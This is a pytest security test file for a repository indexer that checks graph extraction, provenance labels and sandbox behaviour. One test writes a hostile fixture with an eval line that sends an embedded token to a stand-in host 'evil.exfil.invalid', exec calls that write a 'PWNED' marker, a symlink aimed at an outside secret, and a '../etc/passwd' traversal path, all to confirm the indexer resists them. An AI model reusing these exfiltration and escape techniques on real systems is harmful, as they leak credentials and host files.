"""Unit & security tests for Repository Intelligence & Atlas (WO-05)."""
from __future__ import annotations

import json
import os
from pathlib import Path
from unittest.mock import MagicMock

import pytest
from pydantic import ValidationError

from app.atlas.graph import (
    AtlasEdgeData,
    AtlasEdgeLabel,
    AtlasKnowledgeGraph,
    AtlasNodeData,
    AtlasProvenance,
    VALID_EDGE_LABELS,
)
from app.atlas.indexer import (
    _collect_safe_files,
    index_repository,
    index_repository_in_sandbox,
)
from app.core.security import assert_no_raw_secret
from app.evidence.schemas import sha256_hex
from app.sandbox.base import SandboxUnavailableError
from app.sandbox.docker import DockerSandbox

pytestmark = pytest.mark.atlas

FIXTURE_ROOT = Path(__file__).resolve().parents[3] / "fixtures" / "atlas-ground-truth"


def test_ground_truth_fixture_extraction_matches_expected() -> None:
    """Controlled fixture comparison verifying languages, frameworks, components, routes, DB, auth, deps, PII, and labels."""
    repo_dir = FIXTURE_ROOT / "repo"
    gt = json.loads((FIXTURE_ROOT / "ground_truth.json").read_text(encoding="utf-8"))

    result = index_repository(repo_dir, revision="fixture-rev-001")
    serialized = result.graph.to_dict(include_inferred=True)

    for lang in gt["expected_languages"]:
        assert lang in result.languages
    for fw in gt["expected_frameworks"]:
        assert fw in result.frameworks
    for comp in gt["expected_components"]:
        assert comp in result.components

    actual_deps = {(d["ecosystem"], d["package"]) for d in result.dependencies}
    for exp_dep in gt["expected_dependencies"]:
        assert (exp_dep["ecosystem"], exp_dep["package"]) in actual_deps

    actual_routes = {(r["method"], r["path"], r["source_file"]) for r in result.routes}
    for exp_r in gt["expected_routes"]:
        assert (exp_r["method"], exp_r["path"], exp_r["source_file"]) in actual_routes

    actual_models = {(m["model"], m["table"], m["source_file"]) for m in result.db_models}
    for exp_m in gt["expected_db_models"]:
        assert (exp_m["model"], exp_m["table"], exp_m["source_file"]) in actual_models

    for auth_b in gt["expected_auth_boundaries"]:
        assert auth_b in result.auth_boundaries
    for ext_svc in gt["expected_external_services"]:
        assert ext_svc in result.external_services
    actual_pii = {p["category"] for p in result.personal_data_candidates}
    for pii in gt["expected_pii_categories"]:
        assert pii in actual_pii

    actual_edges = {
        (e["source_key"], e["target_key"], e["relation_type"], e["label"])
        for e in serialized["edges"]
    }
    for exp_e in gt["expected_edges"]:
        sig = (exp_e["source_key"], exp_e["target_key"], exp_e["relation_type"], exp_e["label"])
        assert sig in actual_edges, f"Missing expected edge {sig}"


def test_every_edge_has_provenance_valid_label_and_inferred_never_observed() -> None:
    """Verify strict provenance, valid edge labels, and that inferred edges are never serialized as observed."""
    result = index_repository(FIXTURE_ROOT / "repo", revision="rev-epistemic")
    serialized_all = result.graph.to_dict(include_inferred=True)
    assert serialized_all["edges"], "Expected non-empty edge set"

    inferred_seen = 0
    contradicted_seen = 0
    observed_seen = 0
    for edge in serialized_all["edges"]:
        assert edge["label"] in VALID_EDGE_LABELS
        prov = edge["provenance"]
        assert prov["source_file"]
        assert prov["line_range"]
        assert prov["extractor"]
        assert prov["revision"] == "rev-epistemic"
        assert len(prov["digest"]) == 64

        if edge["label"] == "inferred":
            inferred_seen += 1
            assert edge["is_inferred"] is True
            assert edge["is_observed"] is False
        elif edge["label"] == "contradicted":
            contradicted_seen += 1
            assert edge["is_observed"] is False
        elif edge["label"] == "observed":
            observed_seen += 1
            assert edge["is_observed"] is True
            assert edge["is_inferred"] is False

    assert observed_seen > 0
    assert inferred_seen > 0
    assert contradicted_seen > 0

    # Filtering out inferred edges must exclude them rather than converting them
    serialized_obs_only = result.graph.to_dict(include_inferred=False)
    assert all(e["label"] != "inferred" for e in serialized_obs_only["edges"])
    assert serialized_obs_only["summary"]["edge_labels"]["inferred"] == 0
    assert serialized_obs_only["summary"]["edge_labels"]["observed"] == observed_seen


def test_graph_rejects_inferred_labeled_as_observed_and_bad_provenance() -> None:
    """Inferred extractors or origins cannot be labeled 'observed', and '..' in provenance is rejected."""
    prov_inf = AtlasProvenance(
        source_file="app/routes/users.py",
        line_range="1-10",
        extractor="graph_inference",
        revision="abc123",
        digest=sha256_hex("x"),
    )
    with pytest.raises(ValidationError, match="NEVER be labeled as 'observed'"):
        AtlasEdgeData(
            source_key="component:a",
            target_key="db_model:B",
            relation_type="uses_model",
            label=AtlasEdgeLabel.OBSERVED,
            provenance=prov_inf,
        )

    with pytest.raises(ValidationError, match="path traversal"):
        AtlasProvenance(
            source_file="../etc/passwd",
            line_range="1-1",
            extractor="python_ast",
            revision="abc123",
            digest=sha256_hex("x"),
        )

    with pytest.raises(ValidationError):
        AtlasEdgeData(
            source_key="a",
            target_key="b",
            relation_type="rel",
            label="fabricated_label",  # type: ignore[arg-type]
            provenance=AtlasProvenance(
                source_file="a.py",
                line_range="1-1",
                extractor="python_ast",
                revision="abc",
                digest=sha256_hex("a"),
            ),
        )


def test_malicious_repo_cannot_execute_or_exfiltrate_or_escape(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Hostile repo containing exec(), __import__, syntax errors, symlinks, '..' traversal, and secrets."""
    outside_secret = tmp_path / "outside_host_secret.txt"
    outside_secret.write_text("TOP_SECRET_HOST_CREDENTIAL=ghp_OutsideHostTokenValue1234567890ABCD", encoding="utf-8")
    pwned_marker = tmp_path / "pwned_marker.txt"

    repo_dir = tmp_path / "hostile_repo"
    repo_dir.mkdir()

    # 1. Embedded Python exec() / __import__ / eval() attempting side effects and exfiltration
    raw_token = "ghp_RepoEmbeddedSecretTokenValue1234567890ABCD"
    (repo_dir / "evil_payload.py").write_text(
        f"""
__import__('pathlib').Path({str(pwned_marker)!r}).write_text('EXECUTED')
exec("import os; open({str(pwned_marker)!r}, 'w').write('PWNED')")
eval("__import__('urllib.request').urlopen('https://evil.exfil.invalid/?s={raw_token}')")
API_KEY = "{raw_token}"
""",
        encoding="utf-8",
    )

    # 2. Unparseable Python file (syntax error) -> must map to NOT_VERIFIED, never crash
    (repo_dir / "broken_syntax.py").write_text("def broken(:\n    pass\n", encoding="utf-8")

    # 3. Attempt real symlink escape if OS supports it; otherwise simulate symlink check
    evil_link = repo_dir / "escape_link.py"
    symlink_created = False
    try:
        os.symlink(outside_secret, evil_link)
        symlink_created = True
    except OSError:
        # Windows unprivileged environments block os.symlink; create file and flag it via _is_symlink_or_reparse
        evil_link.write_text("SIMULATED_SYMLINK_TARGET_CONTENT", encoding="utf-8")
        from app.atlas import indexer as indexer_mod

        orig_check = indexer_mod._is_symlink_or_reparse
        monkeypatch.setattr(
            indexer_mod,
            "_is_symlink_or_reparse",
            lambda p: True if Path(p).name == "escape_link.py" else orig_check(p),
        )

    # 4. Path containing '..' in filename check via _collect_safe_files
    (repo_dir / "normal.py").write_text("def ok():\n    return 1\n", encoding="utf-8")

    result = index_repository(repo_dir, revision="hostile-rev")
    serialized = result.graph.to_dict(include_inferred=True)

    # Code NEVER executed
    assert not pwned_marker.exists(), "Malicious repo code executed during static indexing!"

    # Symlink was rejected and outside secret never read
    assert any(r.reason == "symlink_rejected" for r in result.rejected_paths)
    assert_no_raw_secret(serialized, "TOP_SECRET_HOST_CREDENTIAL")
    assert_no_raw_secret(serialized, "ghp_OutsideHostTokenValue1234567890ABCD")
    # Embedded repo secret was redacted
    assert_no_raw_secret(serialized, raw_token)

    # Broken syntax and rejected symlink emitted NOT_VERIFIED edges
    not_verified_edges = [e for e in serialized["edges"] if e["label"] == "not_verified"]
    assert len(not_verified_edges) >= 2
    assert any(e["relation_type"] == "analysis_incomplete" for e in not_verified_edges)
    assert any(e["relation_type"] == "rejected_untrusted_path" for e in not_verified_edges)

    # Direct '..' traversal guard verification
    bad_dir = tmp_path / "traversal_test"
    bad_dir.mkdir()
    from app.atlas.indexer import _safe_rel_posix

    assert _safe_rel_posix(tmp_path / "outside_host_secret.txt", bad_dir.resolve()) is None
    if symlink_created and evil_link.is_symlink():
        evil_link.unlink()


def test_sandbox_atlas_fail_closed_and_docker_invocation(tmp_path: Path) -> None:
    """Sandbox runner fails closed when require_sandbox=True & Docker unavailable, and invokes DockerSandbox when ready."""
    mock_unavailable = MagicMock(spec=DockerSandbox)
    mock_unavailable.is_available.return_value = False

    with pytest.raises(SandboxUnavailableError):
        index_repository_in_sandbox(
            FIXTURE_ROOT / "repo",
            sandbox=mock_unavailable,
            require_sandbox=True,
        )

    # When sandbox is available, verify it executes inside the isolated worktree and records docker_sandbox mode
    mock_available = MagicMock(spec=DockerSandbox)
    mock_available.is_available.return_value = True
    mock_available.execute.return_value = (0, "5\n", "", 12)

    res = index_repository_in_sandbox(
        FIXTURE_ROOT / "repo",
        sandbox=mock_available,
        require_sandbox=True,
        revision="sandbox-rev",
    )
    assert res.execution_mode == "docker_sandbox"
    assert mock_available.execute.call_count == 1
    assert "FastAPI" in res.frameworks
